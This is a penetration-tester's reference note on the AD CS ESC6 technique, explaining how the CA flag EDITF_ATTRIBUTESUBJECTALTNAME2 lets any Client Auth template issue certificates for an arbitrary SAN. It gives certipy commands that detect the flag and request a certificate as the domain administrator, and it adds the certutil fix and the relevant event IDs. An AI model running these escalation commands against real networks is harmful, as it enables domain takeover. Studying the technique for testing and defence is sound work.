---
note_id: AD-4C-18
title: "AD CS ESC6 (CA-wide SAN policy)"
type: technique
phase: privesc
mitre: [T1649]
impact_tier: standard
state_modifying: false
tools: [certipy, certify]
canvas_node_id: 757ffd7727b0
tags: [active-directory, technique, phase/privesc, mitre/T1649]
---

# AD CS ESC6 (CA-wide SAN policy)

**MITRE:** `T1649`  |  **Phase:** `privesc`  |  **Tools:** `certipy`, `certify`
> **Detection:** Review CA policy flags and correlate certificate requests with subject/SAN values that differ from directory-derived identity.

---

### Affected object / attribute
**CA registry flag `EDITF_ATTRIBUTESUBJECTALTNAME2`**.

### Concept (deep)
The flag makes **every template** accept a CSR-supplied SAN → any Client Auth template becomes ESC1-equivalent.

### Commands
```bash
# ── Detect the flag ──────────────────────────────────────────────────
certipy find -u lowpriv@corp.local -p 'Password123!' \
  -dc-ip 10.10.10.5 -vulnerable -stdout
# Output: "User Specified SAN: Enabled"

# ── Exploit any template ─────────────────────────────────────────────
certipy req -u lowpriv@corp.local -p 'Password123!' \
  -ca CORP-CA -template User -upn administrator@corp.local

# ── Fix (clear the flag) ─────────────────────────────────────────────
certutil -config "CORP-CA\dc01" -setreg policy\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2
# Restart CertSvc.
```

### Detection
CA registry change (**4657**) + restart of `CertSvc`; **4886** SAN mismatch.

---

## Connections
- **Parent MOC:** [[04c - AD CS Exploitation Pipeline]]
- **Upstream / Prerequisites:** [[AD CS ESC7 (CA management rights)]] *(enable CA SAN)*
- **Related Concepts:** [[ADCS ESC1]], [[AD CS ESC16 (CA security-extension suppression)]]
- **Tools Used:** [[Certipy]], [[Certify]]
- **Visual Map:** [[AD.canvas]]
